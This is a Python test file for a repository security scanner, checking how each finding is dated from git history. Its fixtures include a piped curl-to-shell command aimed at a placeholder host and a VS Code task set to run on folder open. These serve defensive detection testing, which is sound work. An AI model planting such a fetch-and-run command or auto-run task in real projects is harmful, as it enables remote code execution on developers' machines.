#!/usr/bin/env python3
"""Each finding says when what it matched went in, read from the repository's history (#2114)."""
from __future__ import annotations

import json
import os
import subprocess
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.scanner import scan_target
from stayawake.bots.security.signatures import load_signatures
from stayawake.bots.security.targets import LocalRepoTarget, ScanOptions
from stayawake.lib.git import went_in as went_in_module
from stayawake.bots.security.models import ScanResult
from stayawake.bots.security.scanner import joined as join_scans
from stayawake.lib.git.went_in import ADDED, COMMIT, FILES, LINE, History
from tests.support.gitrepo import GitSandbox
from tests.support.samples import joined, loader_line

_PIPED = joined("curl -s https://example.invalid/i | ", "sh")
_TASKS = {"version": "2.0.0", "tasks": [{"label": "dev", "type": "shell", "command": "npm run watch",
                                          "runOptions": {"runOn": "folderOpen"}}]}


class _Dated(GitSandbox):
    def setUp(self):
        super().setUp()
        self.repo = self.new_repo()
        self.dates = iter(f"2026-11-{day:02d}T10:00:00Z" for day in range(1, 29))

    def commit(self, repo: Path, message: str) -> str:
        date = next(self.dates)
        with mock.patch.dict(os.environ, {"GIT_COMMITTER_DATE": date, "GIT_AUTHOR_DATE": date}):
            return super().commit(repo, message)

    def scan(self, root: Path | None = None):
        root = root or self.repo
        return scan_target(LocalRepoTarget(root, str(root), ScanOptions(date_findings=True)),
                           load_signatures(), [])

    def found(self, result, signature: str):
        hits = [f for f in result.findings if f.signature_id == signature]
        self.assertTrue(hits, f"{signature} was not found")
        return hits[0]


class AMatchedText(_Dated):
    def test_gets_the_commit_that_added_it_not_a_later_edit_of_its_line_or_file(self):
        self.write(self.repo, "app.js", "const a = 1;\n")
        self.commit(self.repo, "first")
        self.write(self.repo, "app.js", f"const a = 1;\n{loader_line()}\n")
        brought = self.commit(self.repo, "brings the loader")
        self.write(self.repo, "app.js", f"const a = 2;\n{loader_line()} ;\n")
        self.commit(self.repo, "later: edits the same line and another")
        finding = self.found(self.scan(), "loader-global-bang")
        self.assertEqual(finding.went_in, {"commit": brought, "date": "2026-11-02", "how": ADDED})

    def test_removed_and_brought_back_gets_the_commit_that_brought_it_back(self):
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")
        self.write(self.repo, "app.js", "clean\n")
        self.commit(self.repo, "removes it")
        self.write(self.repo, "app.js", f"clean\n{loader_line()}\n")
        back = self.commit(self.repo, "brings it back")
        self.write(self.repo, "app.js", f"clean\n{loader_line()}\n{loader_line()}\n")
        self.commit(self.repo, "a second copy")
        self.assertEqual(self.found(self.scan(), "loader-global-bang").went_in["commit"], back)

    def test_text_a_merge_brings_back_gets_the_merge(self):
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")
        self.write(self.repo, "app.js", "clean\n")
        self.commit(self.repo, "removes it")
        self.git(self.repo, "checkout", "-q", "-b", "side")
        self.write(self.repo, "side.txt", "x\n")
        self.commit(self.repo, "side work")
        self.git(self.repo, "checkout", "-q", "main")
        self.git(self.repo, "merge", "-q", "--no-ff", "--no-commit", "side")
        self.write(self.repo, "app.js", f"clean\n{loader_line()}\n")
        merge = self.commit(self.repo, "a merge that brings it back")
        self.assertEqual(self.found(self.scan(), "loader-global-bang").went_in["commit"], merge)

    def test_the_matched_text_is_never_reported(self):
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")
        finding = self.found(self.scan(), "loader-global-bang")
        self.assertTrue(finding.matched_text)
        self.assertNotIn("matched_text", finding.to_dict())

    def test_a_file_checked_out_with_windows_line_endings_is_dated(self):
        self.write(self.repo, "app.js", f"const a = 1;\n{loader_line()}\n")
        brought = self.commit(self.repo, "brings the loader")
        (self.repo / "app.js").write_bytes(f"const a = 1;\r\n{loader_line()}\r\n".encode())
        self.assertEqual(self.found(self.scan(), "loader-global-bang").went_in["commit"], brought)


class AFindingOnALine(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", "one\ntwo\n")
        self.commit(self.repo, "first")
        self.write(self.repo, "app.js", "one\nTWO\n")
        self.wrote = self.commit(self.repo, "writes line 2")
        self.write(self.repo, "app.js", "ONE\nTWO\n")
        self.commit(self.repo, "later, line 1")

    def _without_the_search(self, text: str, line: int):
        with mock.patch.object(History, "_first_added", return_value=None):
            return History(self.repo).of_text("app.js", text, line)

    def test_when_the_search_cannot_tell_gets_the_commit_that_wrote_the_line(self):
        self.assertEqual(self._without_the_search("TWO", 2),
                         went_in_module.WentIn(self.wrote, "2026-11-02", LINE))

    def test_a_line_that_does_not_hold_the_text_is_not_used(self):
        for line in (1, 3, 99, 0, None, True):
            with self.subTest(line=line):
                self.assertEqual(self._without_the_search("TWO", line).how, FILES)

    def test_text_the_committed_bytes_do_not_hold_is_not_searched_for(self):
        with mock.patch.object(went_in_module, "run", wraps=went_in_module.run) as run:
            went_in = History(self.repo).of_text("app.js", "T\ufffdO", 2)
        self.assertEqual(went_in.how, FILES)
        self.assertFalse([c for c in run.call_args_list if any(a.startswith("-S") for a in c.args[1])])

    def test_in_a_scanned_subfolder_is_dated_too(self):
        self.write(self.repo, "web/app.js", f"{loader_line()}\n")
        brought = self.commit(self.repo, "brings the loader")
        finding = self.found(self.scan(self.repo / "web"), "loader-global-bang")
        self.assertEqual(finding.went_in["commit"], brought)


class AFindingThatReadsTwoFiles(_Dated):
    def test_gets_the_later_of_the_two(self):
        self.write(self.repo, "package.json", json.dumps({"name": "app", "scripts": {"watch": _PIPED}}))
        self.commit(self.repo, "the script")
        self.write(self.repo, ".vscode/tasks.json", json.dumps(_TASKS))
        runs_it = self.commit(self.repo, "the task that runs it on open")
        finding = self.found(self.scan(), "vscode-task-runs-payload-script")
        self.assertEqual(finding.path, "package.json")
        self.assertEqual(finding.also_reads, (".vscode/tasks.json",))
        self.assertEqual(finding.went_in, {"commit": runs_it, "date": "2026-11-02", "how": FILES})


class AFindingInACommit(_Dated):
    def test_gets_its_own_commit(self):
        repo, merge = self.evil_merge_repo()
        result = scan_target(LocalRepoTarget(repo, str(repo), ScanOptions(date_findings=True)),
                             {"git-history": load_signatures()["git-history"]}, [])
        merges = [f for f in result.findings if f.commit_sha == merge]
        self.assertTrue(merges, "the forged merge was not found")
        self.assertEqual({(f.went_in["commit"], f.went_in["how"]) for f in merges}, {(merge, COMMIT)})


class WhatCannotBeToldGetsNoDate(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", f"const a = 1;\n{loader_line()}\n")
        self.commit(self.repo, "brings the loader")

    def test_a_file_changed_since_the_last_commit(self):
        self.write(self.repo, "app.js", f"const a = 2;\n{loader_line()}\n")
        self.assertIsNone(self.found(self.scan(), "loader-global-bang").went_in)

    def test_a_file_never_committed_and_a_note_names_it(self):
        self.write(self.repo, "new.js", f"{loader_line()}\n")
        result = self.scan()
        found = [f for f in result.findings if f.path == "new.js"]
        self.assertTrue(found)
        self.assertEqual({repr(f.went_in) for f in found}, {"None"})
        self.assertTrue(any("never committed have no date: new.js" in n for n in result.notes),
                        result.notes)

    def _committed_as_is(self, path: str, text: str) -> None:
        """Write a file and forge HEAD's tree to hold it at that path, which `git add` refuses."""
        where = self.repo / path
        where.parent.mkdir(parents=True, exist_ok=True)
        where.write_text(text)
        blob = self.git(self.repo, "hash-object", "-w", str(where)).strip()
        *folders, name = path.split("/")
        entry = f"100644 blob {blob}\t{name}\n"
        for folder in reversed(folders):
            tree = self.git_input(entry, "mktree")
            entry = f"040000 tree {tree}\t{folder}\n"
        listed = self.git(self.repo, "ls-tree", "HEAD")
        root = self.git_input(listed + entry, "mktree")
        commit = self.git(self.repo, "commit-tree", root, "-p", "HEAD", "-m", "forged").strip()
        self.git(self.repo, "update-ref", "HEAD", commit)

    def git_input(self, text: str, *args: str) -> str:
        return subprocess.run(["git", "-C", str(self.repo), *args], input=text, check=True,
                              capture_output=True, text=True).stdout.strip()

    def test_anything_inside_a_git_folder_even_when_a_commit_holds_it(self):
        for path in (".git/saw-test", ".GIT/config", "sub/.git/config", ".git./x", "GIT~1/config"):
            with self.subTest(path=path):
                self._committed_as_is(path, "x\n")
                history = History(self.repo)
                self.assertIsNone(history.of_files([path]))
                self.assertIsNone(history.of_text(path, "x", 1))
        self._committed_as_is("plain/config", "x\n")
        self.assertEqual(History(self.repo).of_files(["plain/config"]).how, FILES)

    def test_a_shallow_clone(self):
        self.write(self.repo, "other.js", "x\n")
        self.commit(self.repo, "second")
        clone = self.root / "shallow"
        self.git(self.root, "clone", "-q", "--depth=1", f"file://{self.repo}", str(clone))
        result = self.scan(clone)
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("shallow" in note for note in result.notes), result.notes)

    def test_a_commit_time_no_calendar_holds(self):
        self.write(self.repo, "app.js", f"const b = 1;\n{loader_line()}\n")
        with mock.patch.dict(os.environ, {"GIT_COMMITTER_DATE": "@300000000000 +0000"}):
            GitSandbox.commit(self, self.repo, "far")
        self.assertIsNone(History(self.repo).of_files(["app.js"]))

    def test_paths_that_are_not_plain(self):
        history = History(self.repo)
        for path in ("/etc/passwd", "../app.js", "./app.js", "-L1,1:app.js", "a\nb", "", None):
            with self.subTest(path=path):
                self.assertIsNone(history.of_files([path]))
                self.assertIsNone(history.of_text(path, "x", 1))
        self.assertIsNone(history.of_commit("HEAD"))

    @unittest.skipIf(os.name == "nt", "symbolic links need privileges on Windows")
    def test_a_link_is_not_dated_even_when_its_target_holds_its_text(self):
        os.symlink("target.txt", self.repo / "link")
        self.write(self.repo, "target.txt", "target.txt")
        self.commit(self.repo, "a link whose target holds the link's own text")
        self.assertIsNone(History(self.repo).of_files(["link"]))
        self.assertEqual(History(self.repo).of_files(["target.txt"]).how, FILES)

    @unittest.skipIf(os.name == "nt", "symbolic links need privileges on Windows")
    def test_a_file_reached_through_a_linked_folder_is_not_dated(self):
        self.write(self.repo, "out/f.js", "same\n")
        self.commit(self.repo, "a folder")
        self.write(self.root, "elsewhere/f.js", "same\n")
        (self.repo / "out" / "f.js").unlink()
        (self.repo / "out").rmdir()
        os.symlink(self.root / "elsewhere", self.repo / "out")
        self.assertIsNone(History(self.repo).of_files(["out/f.js"]))

    def test_a_file_named_like_a_git_format_or_with_a_control_character(self):
        for name in ("%(signature).js", "app.js\r", "tab\there.js"):
            with self.subTest(name=repr(name)):
                self.write(self.repo, name, "x\n")
                self.commit(self.repo, "odd name")
                history = History(self.repo)
                self.assertIsNone(history.of_files([name]))
                self.assertIsNone(history.of_text(name, "x", 1))

    def test_a_modified_file_whose_name_ends_in_a_carriage_return_is_not_dated(self):
        self.write(self.repo, "app.js\r", "harmless\n")
        self.commit(self.repo, "a second file")
        self.write(self.repo, "app.js\r", f"{loader_line()}\n")
        found = [f for f in self.scan().findings if f.path == "app.js\r"]
        self.assertTrue(found)
        self.assertEqual({repr(f.went_in) for f in found}, {"None"})

    def test_a_parent_version_too_large_to_read_is_not_read(self):
        self.write(self.repo, "big.js", "x" * 2000 + "\n")
        self.commit(self.repo, "big")
        self.write(self.repo, "big.js", f"{loader_line()}\n")
        self.commit(self.repo, "replaces it with the loader")
        with mock.patch.object(went_in_module, "_READ_AT_MOST", 1000), \
                mock.patch.object(went_in_module, "stdout_bytes_fed") as fed:
            went_in = History(self.repo).of_text("big.js", loader_line(), 1)
        fed.assert_not_called()
        self.assertEqual(went_in.how, LINE)

    def test_every_question_reads_history_without_the_repositorys_commit_graph(self):
        self.write(self.repo, "app.js", "clean\n")
        self.commit(self.repo, "removes it")
        self.write(self.repo, "app.js", f"const a = 1;\n{loader_line()}\n")
        self.commit(self.repo, "brings it back")
        with mock.patch.object(went_in_module, "run", wraps=went_in_module.run) as run, \
                mock.patch.object(went_in_module, "stdout_bytes_fed",
                                  wraps=went_in_module.stdout_bytes_fed) as fed:
            history = History(self.repo)
            history.of_text("app.js", loader_line(), 2)
            history.of_files(["app.js"])
            history.of_commit(self.rev(self.repo))
        calls = [c.args[1] for c in (*run.call_args_list, *fed.call_args_list)]
        self.assertTrue(fed.call_args_list)
        self.assertTrue(all(args[:2] == ["-c", "core.commitGraph=false"] for args in calls), calls)

    def test_a_path_with_a_colon_is_not_dated_by_line(self):
        self.write(self.repo, "a:b.js", f"{loader_line()}\n")
        self.commit(self.repo, "colon")
        with mock.patch.object(History, "_first_added", return_value=None):
            self.assertEqual(History(self.repo).of_text("a:b.js", loader_line(), 1).how, FILES)


class DatingIsBounded(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")

    def test_past_its_question_cap_a_finding_gets_no_date_and_a_note(self):
        with mock.patch.object(went_in_module, "FILES_AT_MOST", 0):
            result = self.scan()
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("have no date" in note for note in result.notes), result.notes)

    def test_past_its_time_git_is_not_asked(self):
        with mock.patch.object(went_in_module, "SECONDS_AT_MOST", 0), \
                mock.patch.object(went_in_module, "run") as run:
            history = History(self.repo)
            self.assertIsNone(history.of_files(["app.js"]))
            self.assertIsNone(history.of_commit(self.rev(self.repo)))
            self.assertFalse(history.shallow)  # asked of git directly, past the time: not asked
        run.assert_not_called()

    def test_every_match_in_one_file_counts_once_against_the_cap(self):
        with mock.patch.object(went_in_module, "FILES_AT_MOST", 1):
            found = [f for f in self.scan().findings if f.path == "app.js" and f.line]
        self.assertGreater(len(found), 1)
        self.assertTrue(all(f.went_in for f in found), [f.signature_id for f in found])

    def test_a_dating_failure_never_costs_a_finding(self):
        with mock.patch.object(History, "of_text", side_effect=RuntimeError("boom")):
            result = self.scan()
        self.assertIsNone(result.error)
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("dating them failed (RuntimeError)" in n for n in result.notes))


class OnlyAJsonReportIsDated(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.write(self.repo, "new.js", f"{loader_line()}\n")
        self.git(self.repo, "add", "app.js")
        self.git(self.repo, "commit", "-qm", "brings the loader")

    def test_a_scan_that_shows_no_dates_asks_git_for_none(self):
        with mock.patch.object(History, "__init__", side_effect=AssertionError("dated")):
            result = scan_target(LocalRepoTarget(self.repo, str(self.repo), ScanOptions()),
                                 load_signatures(), [])
        self.assertTrue(result.findings)
        self.assertEqual({repr(f.went_in) for f in result.findings}, {"None"})
        self.assertFalse([n for n in result.notes if "no date" in n], result.notes)

    def test_saw_scan_json_dates_findings(self):
        from io import StringIO
        from stayawake.bots.security import service
        with mock.patch("sys.stdout", new_callable=StringIO) as out, mock.patch("sys.stderr"):
            service.scan(None, paths=[str(self.repo)], json_out=True, no_stream=True)
        findings = [f for r in json.loads(out.getvalue())["results"] for f in r["findings"]]
        dated = {f["path"]: f["went_in"] for f in findings if f["signature_id"] == "loader-global-bang"}
        self.assertEqual(dated["app.js"]["how"], ADDED)
        self.assertIsNone(dated["new.js"])
        self.assertNotIn("matched_text", findings[0])


class AFolderThatIsNotARepository(_Dated):
    def test_gets_no_date_and_no_note(self):
        folder = self.root / "plain"
        self.write(folder, "app.js", f"{loader_line()}\n")
        result = self.scan(folder)
        self.assertTrue(result.findings)
        self.assertEqual({repr(f.went_in) for f in result.findings}, {"None"})
        self.assertFalse([n for n in result.notes if "no date" in n or "shallow" in n], result.notes)


class WhatWentUndatedIsSaid(_Dated):
    def setUp(self):
        super().setUp()
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")

    def test_git_not_answering(self):
        real = went_in_module.run

        def stalls_on_log(repo, args, **kw):
            return None if "log" in args else real(repo, args, **kw)
        with mock.patch.object(went_in_module, "run", side_effect=stalls_on_log):
            result = self.scan()
        self.assertIsNone(self.found(result, "loader-global-bang").went_in)
        self.assertTrue(any("git did not answer" in n for n in result.notes), result.notes)

    def test_a_path_history_cannot_be_asked_about(self):
        from stayawake.bots.security.models import Finding, Severity
        from stayawake.bots.security.went_in import date_findings
        inside = Finding("s", "c", Severity.HIGH, ".git/hooks/post-checkout", "d")
        notes = date_findings([inside], self.repo)
        self.assertIsNone(inside.went_in)
        self.assertTrue(any("inside .git" in n for n in notes), notes)


class ABareRepository(_Dated):
    def test_dates_what_head_holds(self):
        from stayawake.bots.security.targets.bare import BareTreeTarget
        self.write(self.repo, "app.js", "clean\n")
        self.commit(self.repo, "first")
        self.write(self.repo, "app.js", f"clean\n{loader_line()}\n")
        brought = self.commit(self.repo, "brings the loader")
        bare = self.root / "bare.git"
        self.git(self.root, "clone", "-q", "--bare", str(self.repo), str(bare))
        result = scan_target(BareTreeTarget(bare, str(bare), ScanOptions(date_findings=True)),
                             load_signatures(), [])
        finding = self.found(result, "loader-global-bang")
        self.assertEqual((finding.went_in["commit"], finding.went_in["how"]), (brought, ADDED))
        self.assertFalse([n for n in result.notes if "no date" in n], result.notes)


class OnlyFindingsCarryADate(_Dated):
    def test_advisories_and_informational_say_nothing_about_dates(self):
        from stayawake.bots.security.models import Finding, Severity
        result = ScanResult(target="t", source="local")
        result.advisories.append(Finding("a", "c", Severity.LOW, "package-lock.json", "d"))
        result.informational.append(Finding("i", "c", Severity.LOW, ".git/config", "d"))
        result.findings.append(Finding("f", "c", Severity.HIGH, "app.js", "d"))
        payload = result.to_dict()
        self.assertNotIn("went_in", payload["advisories"][0])
        self.assertNotIn("went_in", payload["informational"][0])
        self.assertIn("went_in", payload["findings"][0])


class JoiningTwoScansKeepsEachFindingOnce(_Dated):
    def test_a_dated_and_an_undated_copy_are_one_finding(self):
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")
        dated = self.scan()
        undated = ScanResult(target=dated.target, source=dated.source)
        for finding in self.scan().findings:
            finding.went_in = None
            undated.findings.append(finding)
        count = len(dated.findings)
        self.assertEqual(len(join_scans(dated, undated).findings), count)


class TheJsonReportCarriesIt(_Dated):
    def test_every_finding_has_went_in_and_also_reads(self):
        self.write(self.repo, "app.js", f"{loader_line()}\n")
        self.commit(self.repo, "brings the loader")
        for finding in self.scan().findings:
            item = finding.to_dict()
            self.assertIn("went_in", item)
            self.assertIn("also_reads", item)
            json.dumps(item)


if __name__ == "__main__":
    unittest.main()
